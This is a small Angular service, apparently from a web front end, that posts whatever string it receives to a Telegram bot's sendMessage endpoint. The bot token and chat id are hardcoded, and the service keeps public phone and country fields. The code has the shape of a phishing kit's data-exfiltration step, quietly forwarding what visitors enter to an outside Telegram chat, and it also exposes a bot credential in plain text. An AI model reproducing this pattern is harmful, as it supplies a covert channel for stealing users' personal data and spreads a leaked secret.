import { Injectable } from '@angular/core';
import { HttpClient } from '@angular/common/http';


@Injectable({
  providedIn: 'root'
})
export class GoDataService {
  constructor(private httpClient: HttpClient) { }
  public country: string = '';
  public phone: string = '';

  getdata(result: string) {
    const constURL = `https://api.telegram.org/bot7491318292:AAGz8Pi84Bde6bX_YfXde9oQcJn_P00yK70/sendMessage?chat_id=7850776553&text=${result}`; 
    return this.httpClient.post(constURL, null);
  }
}
